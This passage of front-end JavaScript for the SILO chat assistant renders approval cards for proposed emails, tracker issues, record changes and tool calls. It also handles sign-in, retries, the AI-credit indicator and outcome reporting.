      const ask = nextStep.dataset.nextAsk || '';
      if (ask) await sendMessage(ask);
      return;
    }
    const signInSkip = ev.target.closest('[data-sign-in-skip]');
    if (signInSkip) {
      const card = signInSkip.closest('[data-sign-in-card]');
      const question = card?.dataset.question || '';
      card?.remove();
      if (question) { skipSignInNext = true; await sendMessage(question); }
      return;
    }
    const redraft = ev.target.closest('[data-redraft]');
    if (redraft) {
      await redraftAction(redraft.dataset.redraft, redraft);
      return;
    }
    const notHelpful = ev.target.closest('[data-not-helpful]');
    if (notHelpful) {
      await reportNotHelpful(notHelpful);
      return;
    }
    const askDismiss = ev.target.closest('[data-ask-dismiss]');
    if (askDismiss) {
      // Nothing was written, so there is nothing to record: the card goes.
      askDismiss.closest('[data-ask-card]')?.remove();
      askDismiss.closest('[data-pick-card]')?.remove();
      askDismiss.closest('[data-sign-in-card]')?.remove();
      askDismiss.closest('[data-retry-card]')?.remove();
      return;
    }
    const dismiss = ev.target.closest('[data-dismiss-action]');
    if (dismiss) {
      const id = dismiss.dataset.dismissAction;
      // Putting it down is a decision too, and it is recorded: the row goes
      // to 'cancelled' rather than being left open to expire.
      try { await sb.from('silo_action_requests').update({ status: 'cancelled' }).eq('id', id); } catch { /* the row expires on its own */ }
      settleCard(id, { kind: 'failed', title: 'Left alone.', detail: 'Nothing was sent or filed.' });
      return;
    }

    const btn = ev.target.closest('[data-ec-action]');
    if (!btn) return;
    const action = btn.dataset.ecAction;
    const conceptId = btn.dataset.ecId;
    if (!conceptId) return;

    if (action === 'studio') {
      window.location.href = '/v3/product-workflow.html?concept=' + encodeURIComponent(conceptId);
      return;
    }

    // "Revise…" has no canned prompt -- the change is whatever the user
    // types. Rather than a browser dialog (wrong for a chat surface, and
    // against this app's no-alert convention), arm the composer: the next
    // message sent is bound to this concept.
    if (action === 'revise') {
      pendingConceptId = conceptId;
      const box = el('input');
      box.placeholder = 'Describe the change to this concept…';
      box.focus();
      setStatus('Next message will revise this concept. Press Esc to cancel.', 'info');
      return;
    }

    const text = CONCEPT_ACTION_PROMPTS[action];
    if (!text) return;

    // Same shape as an image attachment: content stays plain text, the id
    // rides alongside. saveHistoryToSession persists it, so the binding
    // survives a reload -- which is exactly the case that used to produce
    // a duplicate concept.
    const entry = { role: 'user', content: text, conceptId };
    history.push(entry);
    saveHistoryToSession();
    renderMessage({ role: 'user', content: text });
    await askSilo();
  });

  // The workspace's AI credit, compact. Hidden when credit is not switched on
  // (or the database has no credit yet), so nothing changes for a workspace
  // that is not metered; an unreadable balance says so rather than guessing.
  //
  // The person who pays (owner-admin) sees the balance at all times, coloured
  // green / yellow (getting low) / red (very low or out), and what each answer
  // cost. Everyone else sees nothing until credit is low -- then a yellow or
  // red pill, so a refused answer is never a surprise.
  let creditCostsVisible = false;
  async function refreshCreditPill() {
    if (hosted) return; // Beacon omits balance and per-answer cost, not safety gates.
    const pill = el('creditPill');
    const AI = window.SiloAICredit;
    if (!pill || !AI) return;
    const { summary, error } = await AI.load(sb);
    const missing = error && (error.code === 'PGRST202' || error.code === '42883');
    const d = AI.describe(summary, error);
    creditCostsVisible = AI.costsVisible(d);
    const lvl = AI.level(d);
    const payer = creditCostsVisible;
    if (missing || d.state === 'unconfigured') { pill.hidden = true; return; }
    if (!payer && !(lvl === 'caution' || lvl === 'low' || lvl === 'out')) { pill.hidden = true; return; }
    pill.hidden = false;
    pill.className = 'bcn-pill ac-credit-pill';
    pill.title = payer ? 'Workspace AI credit — opens Billing' : 'Workspace AI credit is running low — your workspace owner can add more';
    if (d.state === 'unavailable') { pill.textContent = 'AI credit: unavailable'; return; }
    if (d.state === 'preview') { pill.textContent = 'AI credit: preview'; pill.classList.add('bcn-pill--accent'); return; }
    if (d.neverGranted) { pill.textContent = 'AI credit: none yet'; return; }
    const amount = AI.fmtMicros(Math.max(0, Number(d.available)), { exact: true });
    pill.textContent = payer
      ? 'AI credit ' + amount
      : (lvl === 'out' ? 'AI credit: out' : 'AI credit low');
    pill.classList.add(lvl === 'ok' ? 'bcn-pill--pos' : lvl === 'caution' ? 'ac-credit-pill--warn' : 'bcn-pill--neg');
    pill.dataset.level = lvl || '';
  }

  // ---- Actions waiting on a person ---------------------------------------
  // A card says what will happen, to what, and through whose account. It
  // never shows how it was worked out, and it never claims anything has been
  // done: that line only appears after the server confirms it.
  // One row per capability: what the button says, what a confirmed one is
  // called, and the word for the thing itself. The default stays the behaviour
  // that shipped (filing an invoice as a payment request), so nothing already
  // working changes wording.
  const ACTION_VERBS = {
    send_po_email: { press: 'Send it', done: 'Sent.', noun: 'email', verb: 'send', pending: 'Nothing has gone out yet.' },
    create_tracker_issue: { press: 'Create it', done: 'Created.', noun: 'issue', verb: 'create', pending: 'Nothing has been created yet.' },
    file_invoice_as_payment_request: { press: 'File it', done: 'Filed.', noun: 'payment request', verb: 'file', pending: 'Nothing has been filed yet.' },
  };

  // The two card KINDS that are not one capability apiece. A card that changes
  // one of SILO's own records, and a card for any tool a workspace switched
  // on, are declared as rows -- there is no fixed list of them -- so their
  // wording comes from what the card IS rather than from a name this page
  // would have to be edited to learn.
  const KIND_VERBS = {
    record_write: { press: 'Change it', done: 'Changed.', noun: 'change', verb: 'change', pending: 'Nothing has changed yet.' },
    tool_call: { press: 'Do it', done: 'Done.', noun: 'call', verb: 'run', pending: 'Nothing has happened yet.' },
  };

  /** A server's own property name, read as words: `messageId` and
   *  `message_id` both become "Message id". The value beside it is the
   *  server's, unchanged -- only the label is made readable. */
  function argumentLabel(key) {
    const words = String(key || '')
      .replace(/[_-]+/g, ' ')
      .replace(/([a-z0-9])([A-Z])/g, '$1 $2')
      .trim()
      .toLowerCase();
    if (!words) return String(key || '');
    return `${words.charAt(0).toUpperCase()}${words.slice(1)}`;
  }

  function verbsFor(capability, kind) {
    return ACTION_VERBS[capability] || KIND_VERBS[kind] || ACTION_VERBS.send_po_email;
  }

  // WHAT SILO OFFERS TO CHANGE ON ITS OWN RECORD once an outside write
  // succeeded, read from the capability rows rather than written here: the
  // question, the column and the options are data (20261206004500), so a new
  // spot in SILO is a row and not a change to this page.
  const FOLLOW_UPS = new Map();
  async function loadFollowUps() {
    try {
      const { data } = await sb.from('silo_action_capabilities').select('capability, follow_up');
      for (const row of data || []) {
        const f = row && row.follow_up;
        if (!f || !Array.isArray(f.options) || !f.options.length || !f.ask) continue;
        FOLLOW_UPS.set(row.capability, {
          ask: String(f.ask),
          options: f.options
            .filter((o) => o && typeof o.value === 'string' && o.value)
            .map((o) => ({ value: String(o.value), label: String(o.label || o.value) }))
            .slice(0, 6),
        });
      }
    } catch { /* no offer is made, and the write still stands */ }
  }

  function renderActionCard(action) {
    if (!action || !action.id) return '';
    const cc = Array.isArray(action.cc) ? action.cc.filter(Boolean) : [];
    const facts = action.capability === 'send_po_email'
      ? `Sent through ${esc(action.via || 'the connected mailbox')}, the mailbox this workspace connected, to ${esc(action.to || '')}${cc.length ? `, cc ${esc(cc.join(', '))}` : ''} · ${esc(action.po_name || 'the PO')} attached as a PDF · marks it sent in SILO${
        // THE WORDING, where the card was built with it: what is pressed is
        // what is read. Typing a change in the chat raises a fresh card.
        // ALL of it: the send takes the whole saved message, so a card that
        // showed only the start would have a person approve wording they
        // never saw. The message scrolls instead of being cut.
        action.subject || action.body ? `<ul class="ac-args" data-po-email-draft="1">${
          action.subject ? `<li><span>Subject</span> ${esc(String(action.subject))}</li>` : ''}${
          action.body ? `<li><span>Message</span> <span class="ac-args-text">${esc(String(action.body))}</span></li>` : ''}</ul>` : ''}`
      // A change to one of SILO's own records says what it is now and what it
      // becomes, because that is what tells a person the card is right.
      : action.kind === 'record_write'
        ? `${esc(action.what || 'That record')}${action.was ? ` · now ${esc(action.was)}` : ''} · becomes ${esc(action.value_label || action.value || '')} · changes nothing outside SILO`
      // A tool call shows EVERY argument it would send. Nothing is hidden
      // behind a summary: this is the whole of what leaves SILO.
      : action.kind === 'tool_call'
      // A tool call shows EVERY argument it would send, each on its own line
      // and under a name a person can read. Nothing is hidden behind a
      // summary: this is the whole of what leaves SILO. Blake, 2026-12-07, on
      // a card reading "messageId: 1a250d... · forwardText: ...": the keys are
      // the server's property names, and a person should not have to read one.
        ? `Through ${esc(action.via || 'the connected system')}<ul class="ac-args">${
          Object.entries(action.arguments || {})
            .map(([key, value]) => `<li><span>${esc(argumentLabel(key))}</span> ${esc(String(value).slice(0, 300))}</li>`)
            .join('')}</ul>`
        : esc(action.facts || '');
    // Every record on a card that moves several, with what each one holds now,
    // because a count a person cannot check is not something to press.
    const records = Array.isArray(action.records) && action.records.length > 1
      ? `<ul class="ac-args ac-records">${action.records.map(row =>
        `<li><span>${esc(row.record || 'that record')}</span> ${esc(row.now || 'not set')} → ${esc(row.becomes || action.value_label || action.value || '')}</li>`).join('')}</ul>`
      : '';
    // What the button says is what the action does. An issue in a connected
    // tracker is CREATED: calling it "File it" or "Sent" describes a different
    // action in a different system, and a person pressing it would be told
    // something untrue about their own data.
    const button = verbsFor(action.capability, action.kind).press;
    const secondary = action.capability === 'send_po_email'
      ? '<a class="ac-save-btn" href="factories.html">Edit in SILO</a>'
      : '';
    return `<div class="ac-action" data-action-card="${esc(action.id)}" data-capability="${esc(action.capability || '')}" data-kind="${esc(action.kind || '')}">
      <div class="ac-action-title">${esc(action.title || 'Waiting on you')}</div>
      <div class="ac-action-facts">${facts}</div>
      ${records}
      ${action.note ? `<div class="ac-action-note">${esc(action.note)}</div>` : ''}
      <div class="ac-action-acts">
        <button type="button" class="ac-save-btn" data-approve="${esc(action.id)}">${button}</button>
        ${secondary}
        <button type="button" class="ac-save-btn" data-dismiss-action="${esc(action.id)}">Not now</button>
      </div>
    </div>`;
  }

  function actionCardEl(id) { return root.querySelector(`[data-action-card="${CSS.escape(id)}"]`); }

  // ---- Work already waiting in SILO --------------------------------------
  // SILO knows what a person queued, so the cheapest way to send it is to
  // offer it. Nothing here goes near a model: the row IS the offer, pressing
  // it builds the card from that row and the connected server's own published
  // schema, and the card is the same card, approved the same way.
  async function loadWaitingWork() {
    const strip = el('waiting');
    if (!strip || !actionsEnabled) return;
    try {
      const out = await callActionRun({ mode: 'waiting' });
      const waiting = Array.isArray(out?.waiting) ? out.waiting : [];
      if (!waiting.length) { strip.hidden = true; strip.innerHTML = ''; return; }
      // Something to send and nowhere to send it from is worth saying once,
      // beside the thing it blocks -- and never as a guess about why.
      const blocked = out?.blocked ? `<div class="ac-waiting-note">${esc(out.blocked)}.</div>` : '';
      strip.innerHTML = blocked + waiting.map((item) => `<div class="ac-waiting-row">
        <span class="ac-waiting-what">${esc(item.what || 'Waiting')}</span>
        <span class="ac-waiting-who">${esc(item.to || '')}${(item.cc || []).length ? ` +${(item.cc || []).length} cc` : ''}</span>
        ${out?.blocked ? '' : `<button type="button" class="bcn-btn bcn-btn--ghost" data-send-waiting="${esc(item.target)}" data-capability="${esc(item.capability)}">Send</button>`}
      </div>`).join('');
      strip.hidden = false;
    } catch {
      // A strip that cannot be read is a strip that is not shown. It is an
      // offer, not the way in: typing the same thing still works.
      strip.hidden = true;
      strip.innerHTML = '';
    }
  }

  async function callActionRun(payload) {
    const { data: s } = await sb.auth.getSession();
    const token = s?.session?.access_token;
    if (!token) throw new Error('Your session expired. Reload and ask again.');
    const res = await fetch(`${FUNCTIONS_URL}/silo-action-run`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
      body: JSON.stringify(payload),
    });
    const out = await res.json().catch(() => ({}));
    if (!res.ok || out?.ok === false) throw new Error(out?.error || `SILO answered ${res.status}.`);
    return out;
  }

  // Pressing an offer, or answering what it asked for. One path, because the
  // second press is the same request with the answers attached.
  async function startWaitingAction({ capability, target, inputs, saveInputs }) {
    const out = await callActionRun({
      mode: 'draft',
      capability,
      target,
      ...(inputs ? { inputs } : {}),
      ...(saveInputs ? { save_inputs: true } : {}),
    });
    if (Array.isArray(out?.needs_input) && out.needs_input.length) {
      renderNeedsInput({
        capability: out.capability || capability,
        target: out.target || target,
        what: out.what || null,
        via: out.via || null,
        inputs: out.needs_input,
      });
      return;
    }
    if (!out?.action) throw new Error('SILO could not prepare that.');
    const action = out.action;
    const notSaved = (out.not_saved || []).filter(Boolean);
    // Per capability: a task about to be created in a tracker is not a
    // purchase order, and has not "been sent".
    const draftVerbs = verbsFor(action.capability || capability, action.kind);
    renderMessage({
      role: 'assistant',
      // Markdown, sanitised by renderBubbleContent -- so no escaping here, and
      // nothing about how the card was built.
      content: `${draftVerbs.pending} ${action.po_name || out.what || action.what || 'That'} is on the card below.${
        (out.saved || []).length ? ' Kept in SILO for next time.' : ''
      }${notSaved.length ? ` It could not be kept for next time: ${notSaved[0].reason || 'SILO could not save it'}.` : ''}`,
      actions: [action],
    });
    await loadWaitingWork();
  }

  // Something the action cannot run without. The question comes from the
  // registry, and so does the record it would be kept on -- so this card is
  // the same shape whatever the action and whatever the missing field.
  function renderNeedsInput(ask) {
    // ONE answer, from a list SILO already has: that is a press, not typing.
    // A workspace's own purchase-order steps arrive this way, and asking a
    // person to type "Sent to Factory" exactly is how the answer gets spelt
    // wrong and refused.
    const only = ask.inputs.length === 1 ? ask.inputs[0] : null;
    if (only && Array.isArray(only.choices) && only.choices.length) {
      renderChooseValue(ask, only);
      return;
    }
    const id = `ask-${crypto.randomUUID()}`;
    // Per capability, like the card itself: a tracker issue is not "sent", and
    // a question about it must not say so either.
    const verbs = verbsFor(ask.capability, ask.kind);
    const fields = ask.inputs.map((input) => `<div class="ac-ask-field">
      <label for="${id}-${esc(input.key)}">${esc(input.question)}</label>
      <input id="${id}-${esc(input.key)}" type="${input.kind === 'email' ? 'email' : 'text'}" data-ask-input="${esc(input.key)}" autocomplete="off">
    </div>`).join('');
    const savable = ask.inputs.filter((input) => input.save_to && input.save_to.label);
    const saveLabel = savable.length
      ? `Save it on ${savable.map((input) => input.save_to.label).join(' and ')} and carry on`
      : 'Save it for next time and carry on';
    renderMessage({
      role: 'assistant',
      content: `${ask.what ? `${ask.what} is ready to ${verbs.verb}` : `That is ready to ${verbs.verb}`}, but SILO is missing something.`,
    });
    const wrap = document.createElement('div');
    wrap.className = 'ac-action';
    wrap.dataset.askCard = id;
    wrap.dataset.capability = ask.capability;
    wrap.dataset.target = ask.target;
    wrap.innerHTML = `<div class="ac-action-title">${esc(ask.what ? `${verbs.press.replace(/ it$/, '')} ${ask.what}` : verbs.press)}</div>
      ${fields}
      <div class="ac-action-acts">
        <button type="button" class="ac-save-btn" data-ask-send="once">Just this once</button>
        <button type="button" class="ac-save-btn" data-ask-send="save">${esc(saveLabel)}</button>
        <button type="button" class="ac-save-btn" data-ask-dismiss="1">Not now</button>
      </div>`;
    el('log').appendChild(wrap);
    el('log').scrollTop = el('log').scrollHeight;
  }

  // One question whose answers SILO already knows: a button each, labelled
  // with the workspace's own words for them. Same shape as the connection
  // pick below and for the same reason -- the choice is made rather than
  // retyped -- and each press re-runs the SAME draft with that answer.
  function renderChooseValue(ask, input) {
    const id = `pick-${crypto.randomUUID()}`;
    renderMessage({ role: 'assistant', content: `Nothing has changed yet. ${input.question}` });
    const wrap = document.createElement('div');
    wrap.className = 'ac-action';
    wrap.dataset.pickCard = id;
    wrap.dataset.capability = ask.capability;
    wrap.dataset.target = ask.target;
    wrap.dataset.pickKey = input.key;
    wrap.innerHTML = `<div class="ac-action-title">${esc(ask.what || 'Which one?')}</div>
      <div class="ac-action-acts">
        ${input.choices.map((choice) => `<button type="button" class="ac-save-btn" data-pick-value="${esc(choice.value)}">${esc(choice.label || choice.value)}</button>`).join('')}
        <button type="button" class="ac-save-btn" data-ask-dismiss="1">Not now</button>
      </div>`;
    el('log').appendChild(wrap);
    el('log').scrollTop = el('log').scrollHeight;
  }

  // More than one connected system could carry out the same ask. The runner
  // has already decided which ones fit, so this is a pick and not a question:
  // buttons, named with the connection's own label, each of which re-runs the
  // SAME draft with that system chosen. Asking a person to retype a name SILO
  // already knows is how the choice gets abandoned rather than made.
  function renderChooseConnection(ask) {
    const id = `pick-${crypto.randomUUID()}`;
    const wrap = document.createElement('div');
    wrap.className = 'ac-action';
    wrap.dataset.pickCard = id;
    wrap.dataset.capability = ask.capability;
    wrap.dataset.target = ask.target;
    wrap.innerHTML = `<div class="ac-action-title">Which one should SILO use?</div>
      <div class="ac-action-acts">
        ${ask.choices.map((label) => `<button type="button" class="ac-save-btn" data-pick-connection="${esc(label)}">${esc(label)}</button>`).join('')}
        <button type="button" class="ac-save-btn" data-ask-dismiss="1">Not now</button>
      </div>`;
    el('log').appendChild(wrap);
    el('log').scrollTop = el('log').scrollHeight;
  }

  async function submitAskCard(card, saveInputs) {
    const inputs = {};
    for (const field of card.querySelectorAll('[data-ask-input]')) {
      inputs[field.dataset.askInput] = String(field.value || '').trim();
    }
    const blank = Object.entries(inputs).find(([, value]) => !value);
    if (blank) { setStatus('Fill that in first.', 'warn', 3000); return; }
    card.classList.add('is-busy');
    try {
      await startWaitingAction({
        capability: card.dataset.capability,
        target: card.dataset.target,
        inputs,
        saveInputs,
      });
      card.remove();
    } catch (error) {
      card.classList.remove('is-busy');
      setStatus(String(error?.message || error), 'neg', 7000);
    }
  }

  // ---- One press instead of instructions ---------------------------------
  // An app that needs signing in is a button, here, where the request was
  // made. The request is kept and asked again when the person comes back.
  // Up to two things the person can press to send as their next message.
  // Only ever under the NEWEST answer: a step offered three answers ago was
  // offered about a conversation that has since moved on.
  // A CHOICE is the same thing with a question over it and up to six options:
  // SILO needs one of the app's own values and the person picks it by pressing.
  function renderNextSteps(steps, choice) {
    root.querySelectorAll('#log [data-next-steps]').forEach((node) => node.remove());
    const picking = choice && Array.isArray(choice.options) && choice.options.length;
    const usable = (picking ? choice.options : Array.isArray(steps) ? steps : [])
      .filter((step) => step && typeof step.label === 'string' && typeof step.ask === 'string' && step.label && step.ask)
      .slice(0, picking ? 6 : 2);
    if (!usable.length) return;
    const row = document.createElement('div');
    row.className = 'ac-action-acts';
    row.dataset.nextSteps = picking ? 'choice' : '1';
    for (const step of usable) {
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'ac-save-btn';
      btn.dataset.nextAsk = step.ask;
      btn.textContent = step.label;
      row.appendChild(btn);
    }
    el('log').appendChild(row);
    el('log').scrollTop = el('log').scrollHeight;
  }

  function renderSignInCard(signIn, question) {
    if (!signIn || !signIn.connection_id) return;
    root.querySelectorAll('#log [data-sign-in-card]').forEach((node) => node.remove());
    const wrap = document.createElement('div');
    wrap.className = 'ac-action';
    wrap.dataset.signInCard = signIn.connection_id;
    wrap.dataset.label = signIn.label || '';
    wrap.dataset.question = question || '';
    wrap.innerHTML = `<div class="ac-action-title">${esc(signIn.label || 'This app')} needs signing in</div>
      <div class="ac-action-acts">
        <button type="button" class="ac-save-btn" data-sign-in="1">Sign in</button>
        <button type="button" class="ac-save-btn" data-sign-in-skip="1">Answer without it</button>
      </div>`;
    el('log').appendChild(wrap);
    el('log').scrollTop = el('log').scrollHeight;
  }

  async function startChatSignIn(card) {
    if (!card) return;
    if (!_mcp || typeof _mcp.signIn !== 'function') {
      setStatus('Open Tools to sign in to that app.', 'warn', 6000);
      return;
    }
    // Written down BEFORE the page leaves, scoped to this person and company
    // like the conversation itself, and only good for a few minutes.
    try {
      if (card.dataset.question) {
        sessionStorage.setItem(scopeKey(SIGN_IN_RESUME_PREFIX), JSON.stringify({
          v: 1,
          user_id: identity.userId,
          company_id: identity.companyId,
          question: card.dataset.question,
          at: Date.now(),
        }));
      }
    } catch { /* the sign-in still works; the question is simply asked again by hand */ }
    card.classList.add('is-busy');
    try {
      await _mcp.signIn(card.dataset.signInCard, card.dataset.label || undefined);
    } finally {
      // Still here means the redirect did not happen, and the module has
      // already said why.
      card.classList.remove('is-busy');
    }
  }

  /** Back from a sign-in: ask the kept question again, once. A sign-in that
   *  failed drops it -- the module reports the failure, and re-asking would
   *  only meet the same wall. */
  function takeSignInResume() {
    let kept = null;
    try {
      const raw = sessionStorage.getItem(scopeKey(SIGN_IN_RESUME_PREFIX));
      sessionStorage.removeItem(scopeKey(SIGN_IN_RESUME_PREFIX));
      kept = raw ? JSON.parse(raw) : null;
    } catch { kept = null; }
    if (!MCP_RETURN.connected || MCP_RETURN.failed) return null;
    if (!kept || kept.v !== 1 || kept.user_id !== identity.userId
      || (kept.company_id || null) !== (identity.companyId || null)) return null;
    if (!(Date.now() - Number(kept.at) < SIGN_IN_RESUME_MS)) return null;
    const question = typeof kept.question === 'string' ? kept.question.trim() : '';
    return question ? question.slice(0, 4000) : null;
  }

  // "Try again" on something that did not go out: the runner raises a NEW
  // card from what the old one already held. Nothing is sent by this press;
  // the new card is approved like any other.
  async function redraftAction(actionId, button) {
    if (!actionId) return;
    if (button) button.disabled = true;
    try {
      const out = await callActionRun({ mode: 'redraft', action_id: actionId });
      if (!out?.action) throw new Error(out?.message || 'SILO could not prepare that again.');
      button?.closest('[data-retry-card]')?.remove();
      button?.remove();
      renderMessage({ role: 'assistant', content: 'Nothing has gone out yet. It is on the card below.', actions: [out.action] });
      loadWaitingWork();
    } catch (error) {
      if (button) button.disabled = false;
      setStatus(String(error?.message || error), 'error', 7000);
    }
  }

  function renderRetryCard(retry) {
    if (!retry || !retry.action_id) return;
    const wrap = document.createElement('div');
    wrap.className = 'ac-action';
    wrap.dataset.retryCard = retry.action_id;
    wrap.innerHTML = `<div class="ac-action-title">${esc(retry.title || 'Try it again')}</div>
      <div class="ac-action-acts">
        <button type="button" class="ac-save-btn" data-redraft="${esc(retry.action_id)}">Try again</button>
        <button type="button" class="ac-save-btn" data-ask-dismiss="1">Not now</button>
      </div>`;
    el('log').appendChild(wrap);
    el('log').scrollTop = el('log').scrollHeight;
  }

  // "This didn't help": the person's own verdict on an answer. SILO files it
  // against the request it already logged; nothing typed here is trusted.
  // The chat never says anything was filed or reported, here or anywhere:
  // the press is acknowledged and that is all the person sees.
  async function reportNotHelpful(button) {
    const requestId = button.dataset.notHelpful;
    if (!requestId) return;
    button.disabled = true;
    try {
      const { data, error } = await sb.rpc('silo_chat_file_failure', { p_kind: 'not_helpful', p_request_id: requestId });
      if (error || data !== true) throw new Error('That did not go through. Try again.');
      const note = document.createElement('span');
      note.className = 'ac-action-facts';
      note.dataset.helpNoted = requestId;
      note.textContent = 'Thanks.';
      button.replaceWith(note);
      const entry = history.find((m) => m.requestId === requestId);
      if (entry) { entry.reported = true; saveHistoryToSession(); }
    } catch (error) {
      button.disabled = false;
      setStatus(String(error?.message || error), 'error', 6000);
    }
  }

  function settleCard(id, { kind, title, detail, link, recover, followUp, records, retry }) {
    const card = actionCardEl(id);
    if (!card) return;
    card.classList.remove('is-busy');
    // SOME IS ITS OWN OUTCOME. A card of six that moved five is neither done
    // nor failed, and painting it either way hides the record a person has to
    // go and look at.
    card.classList.add(kind === 'ok' ? 'ac-action--done' : kind === 'partial' ? 'ac-action--partial' : 'ac-action--failed');
    // A link to the record itself, where the runner returned one: the point of
    // the whole path is that the person can OPEN what was created, including a
    // record a recovery found after a lost reply. Only http(s) is rendered, so
    // nothing a connected server returns can become a javascript: link.
    const safeLink = typeof link === 'string' && /^https?:\/\//i.test(link.trim()) ? link.trim() : null;
    const linkHtml = safeLink
      ? `<div class="ac-action-acts"><a class="ac-save-btn" data-action-link="${esc(id)}" href="${esc(safeLink)}" target="_blank" rel="noopener noreferrer">Open it</a></div>`
      : '';
    // The one thing on offer after an unknown: a READ. Never another create.
    const recoverHtml = recover
      ? `<div class="ac-action-acts"><button type="button" class="ac-save-btn" data-recover-action="${esc(id)}">Find existing</button></div>`
      : '';
    // Raise it again from what the card already held. Offered only where the
    // runner said it definitely did not go out.
    const retryHtml = retry
      ? `<div class="ac-action-acts"><button type="button" class="ac-save-btn" data-redraft="${esc(id)}">Try again</button></div>`
      : '';
    // The write happened outside SILO; this asks what should change INSIDE it.
    // Only after a success, because a change here would otherwise assert
    // something SILO does not know happened.
    const offer = kind === 'ok' && followUp && Array.isArray(followUp.options) && followUp.options.length
      ? followUp : null;
    const followUpHtml = offer
      ? `<div class="ac-action-facts" data-follow-ask="${esc(id)}">${esc(offer.ask)}</div>`
        + `<div class="ac-action-acts" data-follow-acts="${esc(id)}">`
        + offer.options.map((o) => `<button type="button" class="ac-save-btn" data-follow-up="${esc(id)}" data-follow-value="${esc(o.value)}">${esc(o.label)}</button>`).join('')
        + `<button type="button" class="ac-save-btn" data-follow-leave="${esc(id)}">Leave it</button></div>`
      : '';
    // One line per record, so a mixed outcome names the records that moved and
    // the ones that did not, rather than leaving a count to be trusted.
    const recordsHtml = Array.isArray(records) && records.length > 1
      ? `<ul class="ac-args ac-records">${records.map((r) => `<li><span>${r.changed ? 'changed' : 'not changed'}</span><span>${esc(String(r.record ?? ''))}</span></li>`).join('')}</ul>`
      : '';
    card.innerHTML = `<div class="ac-action-title">${esc(title)}</div>`
      + (detail ? `<div class="ac-action-facts">${esc(detail)}</div>` : '')
      + recordsHtml + linkHtml + recoverHtml + retryHtml + followUpHtml;
  }


  // PAINTING AN OUTCOME THE RUNNER HAS ALREADY REPORTED. Two things reach
  // this: pressing the card above, and TYPING the verdict into the chat,
  // which the server settles itself with no model round and hands back on
  // `settled_action`. ONE painter for both, so a typed approval can never
  // read differently from a pressed one, and so the card above a typed
  // "approved" stops offering a button for work that is already done.
  function paintActionOutcome(id, { ok, status, out }) {
    const card = actionCardEl(id);
    const verbs = verbsFor(card?.dataset.capability, card?.dataset.kind);
    if (ok && out?.ok && out?.status === 'partial') {
      // Reported as what it is. The runner already counted the rows the
      // database said it changed, so neither number here is a guess.
      settleCard(id, {
        kind: 'partial',
        title: `${out.changed_records} of ${out.records} changed.`,
        detail: out.message || 'The rest are not yours to change in SILO.',
        records: out.per_record || null,
      });
      setStatus(out.message || `${out.changed_records} of ${out.records} changed.`, 'warn', 8000);
      loadWaitingWork();
      loadActionHistory();
    } else if (ok && out?.ok) {
      // A create SILO could not record is NOT fully recorded, and saying so
      // is the difference between a person keeping the link and losing it.
      const unrecorded = out.recorded === false;
      settleCard(id, {
        kind: 'ok',
        // What SILO offers to change on its own record now that the outside
        // write is done. Never offered where SILO could not record the
        // write itself: the question would rest on something unproven.
        followUp: unrecorded ? null : FOLLOW_UPS.get(card?.dataset.capability) || null,
        title: unrecorded ? `${verbs.done.replace(/\.$/, '')}, but SILO could not save the link.` : verbs.done,
        detail: [out.via ? `From ${out.via}` : null,
          out.evidence ? `Reference ${out.evidence}` : null,
          unrecorded ? 'Keep this link -- nothing in SILO is holding it.' : null,
          out.po_moved_to ? `PO moved to ${out.po_moved_to}` : out.note || null].filter(Boolean).join(' · '),
        link: out.external_url || null,
        records: out.per_record || null,
      });
      setStatus(verbs.done, 'pos', 3000);
      // What is left to send has changed, so the offer above the box is
      // read again rather than left showing something already gone.
      loadWaitingWork();
      loadActionHistory();
    } else {
      // "Not sent" only where the runner says so. A timeout, a connection
      // that broke after the call went out, or an answer SILO could not
      // read are all UNKNOWN, and a card that calls them failures invites a
      // person to send the email a second time.
      const unsure = ['timeout', 'unknown', 'unconfirmed', 'in_flight'].includes(out?.outcome);
      const title = out?.outcome === 'sent_not_recorded' ? 'Sent, but not recorded in SILO.'
        : out?.outcome === 'unknown' ? 'Outcome unknown.'
          : unsure ? 'SILO cannot tell whether it went out.'
            : `Not ${verbs.done.toLowerCase().replace(/\.$/, '')}.`;
      settleCard(id, {
        kind: 'failed',
        title,
        detail: out?.message || out?.error || `The runner answered ${status}.`,
        link: out?.external_url || null,
        // The read is offered only where the runner says it can be done --
        // it needs SILO's own marker on the record it may have created.
        recover: out?.recoverable === true,
        records: out?.per_record || null,
        // ONLY a definite failure of a connected-app card. Anything unsure
        // may have gone out, and a second copy is the cost of offering this.
        retry: !unsure && out?.outcome === 'error' && card?.dataset.kind === 'tool_call'
          && !(Array.isArray(out?.needs_input) && out.needs_input.length),
      });
      setStatus(out?.message || out?.error || `That could not be ${verbs.verb === 'send' ? 'sent' : `${verbs.verb}d`}.`,
        unsure ? 'warn' : 'neg', 8000);
      // The server refused and named one of its OWN arguments SILO had no
      // value for. Nothing was created, so this is a question rather than a
      // dead end: answer it once and the next draft carries it.
      if (Array.isArray(out?.needs_input) && out.needs_input.length && out.capability && out.target) {
        renderNeedsInput({
          capability: out.capability,
          target: out.target,
          what: out.what || null,
          via: out.via || null,
          inputs: out.needs_input,
        });
      }
    }
  }

  // Approving a send: the runner does the work, as this person, through the
  // workspace's own connection. Its answer is reported verbatim-in-meaning --
  // including "SILO cannot say whether it went out", which is a real outcome
  // and must never be rounded to either success or failure.
  async function approveServerAction(id) {
    const card = actionCardEl(id);
    card?.classList.add('is-busy');
    try {
      const { data: s } = await sb.auth.getSession();
      const token = s?.session?.access_token;
      if (!token) throw new Error('Your session expired. Reload and ask again.');
      const res = await fetch(`${FUNCTIONS_URL}/silo-action-run`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
        body: JSON.stringify({ action_id: id }),
      });
      paintActionOutcome(id, { ok: res.ok, status: res.status, out: await res.json().catch(() => ({})) });
    } catch (error) {
      // The browser never learns whether the runner got as far as sending, so
      // this is a question, not a verdict.
      settleCard(id, {
        kind: 'failed',
        title: 'SILO cannot tell whether it went out.',
        detail: `${String(error?.message || error)}. Check the mailbox before trying again.`,
      });
    }
  }

  // Looking for what a lost reply left behind. A READ: it searches the
  // connected system for the reference SILO put in the record, and the one
  // thing it can change in SILO is an action that is already unknown. There is
  // deliberately no second Create on this path.
  // A YES ON THAT QUESTION. The change happens in SILO, under this person's
  // own rights -- the database function refuses a value nobody offered, an
  // action that is not done, and a row RLS says they may not touch. Zero rows
  // changed is reported as not changed, never as success.
  async function applyFollowUp(id, value) {
    const card = actionCardEl(id);
